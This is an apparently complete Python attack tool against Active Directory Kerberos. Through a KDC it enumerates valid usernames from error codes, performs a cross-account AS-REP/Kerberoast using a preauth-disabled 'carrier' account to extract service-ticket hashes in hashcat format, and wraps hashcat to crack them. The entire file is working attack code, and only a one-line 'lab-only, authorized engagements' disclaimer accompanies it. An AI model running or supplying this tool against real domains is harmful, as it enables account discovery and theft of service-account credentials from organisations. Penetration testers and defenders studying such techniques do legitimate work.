#!/usr/bin/env python3
"""
Usage:
  kerb-asrep-cross.py enum --realm <REALM> --dc <ip> --wordlist users.txt
  kerb-asrep-cross.py roast --realm <REALM> --dc <ip> --carrier <preauth_off_acct>
                             --targets @spns.txt [--etype rc4|aes256|both]
  kerb-asrep-cross.py crack --hashfile roast.hashes --wordlist rockyou.txt

NOTE: Lab-only. Deploy under written authorization (bug bounty / engagement RoE).
"""
import argparse
import datetime
import os
import random
import socket
import struct
import subprocess
import sys
import time

from pyasn1.codec.der import encoder, decoder
from pyasn1.type.univ import noValue
from impacket.krb5 import constants
from impacket.krb5.asn1 import (
    AS_REQ, AS_REP, KRB_ERROR,
    KERB_PA_PAC_REQUEST, EncryptedData, seq_set, seq_set_iter,
)
from impacket.krb5.constants import (
    ApplicationTagNumbers, EncryptionTypes, ErrorCodes,
    KDCOptions, PreAuthenticationDataTypes, PrincipalNameType,
)
from impacket.krb5.types import KerberosTime, Principal


def send_recv(host, port, data, timeout=10):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    s.connect((host, port))
    s.sendall(struct.pack('>I', len(data)) + data)
    n = struct.unpack('>I', _recvn(s, 4))[0]
    resp = _recvn(s, n)
    s.close()
    return resp


def _recvn(sock, n):
    buf = b''
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError('short read')
        buf += chunk
    return buf

def mk_principal(name_str, ptype=None):
    parts = name_str.split('/')
    if ptype is None:
        ptype = (PrincipalNameType.NT_SRV_INST.value if len(parts) > 1
                 else PrincipalNameType.NT_PRINCIPAL.value)
    p = Principal()
    p.type = ptype
    p.components = parts
    return p


DEFAULT_OPTIONS = constants.encodeFlags([
    KDCOptions.forwardable.value,
    KDCOptions.renewable.value,
    KDCOptions.renewable_ok.value,
    KDCOptions.canonicalize.value,
])


def build_as_req(realm, cname, sname, etypes):
    req = AS_REQ()
    req['pvno']     = 5
    req['msg-type'] = int(ApplicationTagNumbers.AS_REQ.value)

    pr = KERB_PA_PAC_REQUEST()
    pr['include-pac'] = True
    req['padata'] = noValue
    req['padata'][0] = noValue
    req['padata'][0]['padata-type']  = int(PreAuthenticationDataTypes.PA_PAC_REQUEST.value)
    req['padata'][0]['padata-value'] = encoder.encode(pr)

    body = seq_set(req, 'req-body')
    body['kdc-options'] = DEFAULT_OPTIONS
    seq_set(body, 'cname', mk_principal(cname, PrincipalNameType.NT_PRINCIPAL.value).components_to_asn1)
    body['realm'] = realm.upper()
    seq_set(body, 'sname', mk_principal(sname).components_to_asn1)
    now = datetime.datetime.now(datetime.timezone.utc)
    body['till']  = KerberosTime.to_asn1(now + datetime.timedelta(hours=10))
    body['rtime'] = KerberosTime.to_asn1(now + datetime.timedelta(hours=10))
    body['nonce'] = random.getrandbits(31)
    seq_set_iter(body, 'etype', etypes)
    return encoder.encode(req)



def classify(resp):
    """Return a small record describing the KDC response."""
    if not resp:
        return {'kind': 'EMPTY', 'err': None}
    t = resp[0]
    if t in (0x6b, 0x7b):
        r = decoder.decode(resp, asn1Spec=AS_REP())[0]
        return {
            'kind': 'AS_REP',
            'err': None,
            'cname': '/'.join(str(x) for x in r['cname']['name-string']),
            'tkt_sname': '/'.join(str(x) for x in r['ticket']['sname']['name-string']),
            'tkt_etype': int(r['ticket']['enc-part']['etype']),
            'tkt_cipher': bytes(r['ticket']['enc-part']['cipher']),
            'enc_etype': int(r['enc-part']['etype']),
            'enc_cipher': bytes(r['enc-part']['cipher']),
        }
    if t in (0x6e, 0x7e):
        r = decoder.decode(resp, asn1Spec=KRB_ERROR())[0]
        err_code = int(r['error-code'])
        try:
            err_name = ErrorCodes(err_code).name
        except ValueError:
            err_name = f'0x{err_code:x}'
        return {'kind': 'KRB_ERROR', 'err': err_code, 'err_name': err_name}
    return {'kind': f'UNKNOWN(tag=0x{t:02x})', 'err': None}


ETYPE_MAP = {
    'rc4':    [EncryptionTypes.rc4_hmac.value],
    'aes128': [EncryptionTypes.aes128_cts_hmac_sha1_96.value],
    'aes256': [EncryptionTypes.aes256_cts_hmac_sha1_96.value],
    'both':   [EncryptionTypes.aes256_cts_hmac_sha1_96.value,
               EncryptionTypes.aes128_cts_hmac_sha1_96.value,
               EncryptionTypes.rc4_hmac.value],
}


def hashcat_tgs_rep_format(cname, sname, realm, ticket_etype, ticket_cipher):
    """Format ticket.enc-part for hashcat -m 13100 (RC4) / 19600 (AES256) / 19700 (AES128).
    Classic $krb5tgs$ template (same enc-part layout as a real TGS-REP ticket)."""
    if ticket_etype == 23:   # RC4
        checksum = ticket_cipher[:16].hex()
        payload  = ticket_cipher[16:].hex()
        return f'$krb5tgs$23$*{sname}${realm.upper()}${sname}*${checksum}${payload}'
    if ticket_etype == 17:   # AES128
        payload  = ticket_cipher[:-12].hex()
        checksum = ticket_cipher[-12:].hex()
        return f'$krb5tgs$17$*{sname}${realm.upper()}${sname}*${checksum}${payload}'
    if ticket_etype == 18:   # AES256
        payload  = ticket_cipher[:-12].hex()
        checksum = ticket_cipher[-12:].hex()
        return f'$krb5tgs$18$*{sname}${realm.upper()}${sname}*${checksum}${payload}'
    return f'# unsupported etype {ticket_etype}'


def cmd_roast(args):
    etypes = ETYPE_MAP[args.etype]
    targets = _load_list(args.targets)
    print(f'[+] F6 roast: carrier={args.carrier}, targets={len(targets)}, etype={args.etype}', file=sys.stderr)

    out = open(args.out, 'w') if args.out else sys.stdout
    hits = 0
    for t in targets:
        req = build_as_req(args.realm, args.carrier, t, etypes)
        try:
            resp = send_recv(args.dc, 88, req)
        except Exception as e:
            print(f'[!] {t}: transport error: {e}', file=sys.stderr)
            continue
        r = classify(resp)
        if r['kind'] == 'AS_REP':
            hash_line = hashcat_tgs_rep_format(
                r['cname'], r['tkt_sname'], args.realm,
                r['tkt_etype'], r['tkt_cipher'])
            out.write(hash_line + '\n')
            out.flush()
            hits += 1
            print(f'[+] {t:40s} → AS_REP  tkt_etype={r["tkt_etype"]}  cipher={len(r["tkt_cipher"])}B  (hash written)', file=sys.stderr)
        else:
            print(f'[-] {t:40s} → {r["kind"]}  err={r.get("err_name", r.get("err"))}', file=sys.stderr)
        if args.delay > 0:
            time.sleep(args.delay)
    print(f'[+] {hits}/{len(targets)} hashes extracted', file=sys.stderr)
    if args.out:
        out.close()


def cmd_enum(args):
    """For each candidate principal, classify: existing+preauth_on / existing+preauth_off /
    nonexistent. Based on observable response codes from an AS-REQ with no pa-data."""
    # enum --wordlist is always a file path (unlike roast --targets which allows inline)
    with open(args.wordlist) as f:
        names = [l.strip() for l in f if l.strip() and not l.strip().startswith('#')]
    print(f'[+] silent enum: {len(names)} candidates against {args.dc}', file=sys.stderr)
    for n in names:
        req = build_as_req(args.realm, n, 'krbtgt/' + args.realm.upper(),
                           ETYPE_MAP[args.etype])
        try:
            resp = send_recv(args.dc, 88, req)
        except Exception as e:
            print(f'[!] {n}: {e}', file=sys.stderr)
            continue
        r = classify(resp)
        if r['kind'] == 'AS_REP':
            print(f'{n}\tPREAUTH_OFF\tasrep_available')
        elif r['kind'] == 'KRB_ERROR':
            if r['err'] == 25:            # KDC_ERR_PREAUTH_REQUIRED
                print(f'{n}\tPREAUTH_ON\texists_silent_f5')
            elif r['err'] == 6:           # KDC_ERR_C_PRINCIPAL_UNKNOWN
                print(f'{n}\tNONEXISTENT\tproc_err_f8')
            else:
                print(f'{n}\tOTHER\terr={r.get("err_name", r["err"])}')
        if args.delay > 0:
            time.sleep(args.delay)


def cmd_crack(args):
    """Thin wrapper around hashcat. Chooses the mode from the first hash line."""
    with open(args.hashfile) as f:
        first = f.readline().strip()
    if first.startswith('$krb5tgs$23$'):
        mode = '13100'
    elif first.startswith('$krb5tgs$18$'):
        mode = '19600'
    elif first.startswith('$krb5tgs$17$'):
        mode = '19700'
    else:
        print(f'[!] unknown hash shape: {first[:40]}', file=sys.stderr); sys.exit(1)
    print(f'[+] hashcat mode {mode}', file=sys.stderr)
    cmd = ['hashcat', '-m', mode, '-a', '0', args.hashfile, args.wordlist] + list(args.extra or [])
    subprocess.run(cmd, check=False)


def _load_list(arg):
    if arg.startswith('@'):
        return [l.strip() for l in open(arg[1:]) if l.strip() and not l.strip().startswith('#')]
    return [x for x in arg.split(',') if x]


def main():
    p = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    p.add_argument('--dc', required=True, help='KDC IP/hostname')
    p.add_argument('--realm', required=True, help='Kerberos realm (uppercased)')
    p.add_argument('--delay', type=float, default=0.0,
                   help='seconds between requests (rate limit)')

    sub = p.add_subparsers(dest='cmd', required=True)

    pe = sub.add_parser('enum', help='F5+F8 silent user enumeration')
    pe.add_argument('--wordlist', required=True,
                    help='file of candidate usernames (or @list.txt)')
    pe.add_argument('--etype', default='rc4', choices=list(ETYPE_MAP),
                    help='etypes to offer (default rc4)')
    pe.add_argument('--delay', type=float, default=argparse.SUPPRESS,
                    help='seconds between requests (same as parent --delay; '
                         'accepted here too for convenience)')

    pr = sub.add_parser('roast', help='F6 cross-account AS-REP Kerberoast')
    pr.add_argument('--carrier', required=True,
                    help='SAM of a preauth-OFF account in the domain')
    pr.add_argument('--targets', required=True,
                    help='comma-separated list or @file; each entry is a target '
                         'SAM or SPN (e.g. svc_default, MSSQLSvc/host:1433)')
    pr.add_argument('--etype', default='rc4', choices=list(ETYPE_MAP),
                    help='ticket encryption type (default rc4 fastest to crack)')
    pr.add_argument('--out', help='output hashfile (default stdout)')
    pr.add_argument('--delay', type=float, default=argparse.SUPPRESS,
                    help='seconds between requests (same as parent --delay; '
                         'accepted here too for convenience)')

    pc = sub.add_parser('crack', help='hashcat wrapper')
    pc.add_argument('--hashfile', required=True)
    pc.add_argument('--wordlist', required=True)
    pc.add_argument('extra', nargs='*', help='extra hashcat args')

    args = p.parse_args()
    {'enum': cmd_enum, 'roast': cmd_roast, 'crack': cmd_crack}[args.cmd](args)


if __name__ == '__main__':
    sys.exit(main() or 0)
